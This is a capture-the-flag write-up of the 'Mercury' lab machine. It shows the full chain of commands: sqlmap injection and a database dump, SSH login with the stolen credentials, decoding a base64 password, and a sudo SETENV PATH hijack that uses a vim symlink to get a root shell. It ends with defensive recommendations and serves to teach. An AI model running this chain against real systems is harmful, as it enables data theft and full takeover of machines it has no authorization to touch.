# Mercury — CTF Writeup

**Target:** 192.168.1.120
**Result:** Root and user flags obtained.

> **AI disclosure:** AI was used to help interpret the final privilege
> escalation step (a PATH-hijack / symlink technique) after consulting the
> class walkthrough, and to help organize this writeup from raw notes. All
> commands below were run and verified by me.

---

## Executive Summary

This engagement found a web application vulnerable to SQL injection, which
exposed a full database dump including user credentials. Those credentials
allowed SSH access, and a notes file on the server exposed a second,
base64-encoded password. That second account had a dangerously broad `sudo`
rule (`SETENV`) that, combined with a predictable `$PATH`, allowed full
escalation to root.

**Risk: High** — an unauthenticated SQL injection vulnerability led directly
to full system compromise.

---

## Recon

**Step 1 — Host discovery**

```bash
sudo arp-scan 192.168.1.0-192.168.1.250
```

Identified the target at `192.168.1.120`.

**Step 2 — Port scan**

```bash
nmap -A 192.168.1.120
```

Result: two open services.

| Port | Service |
|------|---------|
| 22 | SSH |
| 8080 | HTTP |

**Step 3 — Web check**

```
http://192.168.1.120:8080
```

The root page returned a generic "site under development" message — not a
dead end, just a sign to look for other paths on the server rather than
assuming nothing was there.

**Step 4 — Directory discovery**

```bash
dirb http://192.168.1.120:8080/
```

Found `/robots.txt`.

**Step 5 — Following the trail**

```
http://192.168.1.120:8080/robots.txt
http://192.168.1.120:8080/mercuryfacts/
```

`robots.txt` disallowed `/`, which — rather than hiding the site — pointed
directly at it. `/mercuryfacts/` led to a working page with a "Load a fact"
button that passed a `fact id` parameter, a classic injectable pattern worth
testing.

---

## Exploitation — SQL Injection

**Step 6 — Automated SQLi testing**

```bash
sqlmap -u http://192.168.1.120:8080/mercuryfacts/ --dbs --batch
sqlmap -u http://192.168.1.120:8080/mercuryfacts -D mercury --dump-all --batch
```

Result: the `fact id` parameter was confirmed injectable (MySQL, time-based
blind). The first command enumerated available databases and found
`mercury`. The second dumped its contents, which included a `users` table
with a `webmaster` account and password hash.

**Why `--batch`:** it accepts sqlmap's default answers automatically so the
scan runs unattended — standard for a non-interactive dump like this.

---

## Foothold

**Step 7 — SSH as webmaster**

```bash
ssh webmaster@192.168.1.120
cat user_flag.txt
cd mercury_proj/
ls
cat notes.txt
```

`notes.txt` contained a second account's credentials, base64-encoded:

```bash
echo "bWVyY3VyeW1lYW5kaWFtZXRlcmlzNDg4MGttCg==" | base64 -d
```

Decoded to the password for a `linuxmaster` account.

**Why this matters:** base64 is encoding, not encryption — storing a
password this way provides no real protection, only the illusion of it.

---

## Privilege Escalation — webmaster → linuxmaster → root

**Step 8 — Checking sudo rights**

```bash
su linuxmaster
sudo -l
```

Result: `linuxmaster` can run `/usr/bin/check_syslog.sh` as root, with the
`SETENV` tag.

**Why `SETENV` matters:** normally `sudo` strips your environment variables
before running a command, specifically to prevent this kind of attack.
`SETENV` disables that protection — meaning anything `check_syslog.sh`
depends on from the environment (like `$PATH`) can be controlled by the
user running it, even though the script itself runs as root.

**Step 9 — Reading the script**

```bash
head -n 5 /usr/bin/check_syslog.sh
```

```bash
#!/bin/bash
tail -n 10 /var/log/syslog
```

The script calls `tail` without an absolute path — it trusts whatever
`tail` resolves to via `$PATH`.

**Step 10 — PATH hijack**

```bash
ln -s /usr/bin/vim tail
export PATH=$(pwd):$PATH
sudo --preserve-env=PATH /usr/bin/check_syslog.sh
```

This creates a fake `tail` in the current directory that's actually `vim`,
then puts that directory first in `$PATH`. `--preserve-env=PATH` carries that
manipulated `$PATH` through to the root-run script — made possible by
`SETENV`. When the script tries to run `tail`, it runs the fake one (`vim`)
instead — as root.

```
:!/bin/bash
cd /root
cat root_flag.txt
```

Inside vim, `:!/bin/bash` runs a shell command without closing the editor.
Since vim itself is running as root at this point, the shell it spawns is
also root. Root flag captured.

---

## Key Lessons

| Mistake / gap | Correction |
|---|---|
| Didn't fully understand the PATH-hijack step at first | Looked it up, confirmed the mechanism (SETENV disabling env stripping, PATH resolution order) before writing it up — don't just copy a walkthrough command without understanding why it works |
| Treated the dead-looking webpage as a dead end initially | A "down for development" page doesn't mean no other paths exist — `robots.txt` and directory brute-forcing found the real target |

## Fix / Defensive Recommendations

- **Input validation:** the `fact id` parameter needed parameterized queries
  or an ORM — string concatenation into SQL is what made this injectable.
- **Credential storage:** never store passwords with base64 "encoding" —
  use a proper password hash (bcrypt/argon2) and don't leave notes files
  with credentials on disk at all.
- **sudo rules:** avoid `SETENV` unless absolutely required. If a script
  needs elevated rights, call binaries by their absolute path (`/usr/bin/tail`)
  inside the script so `$PATH` manipulation can't substitute a different
  binary.

---
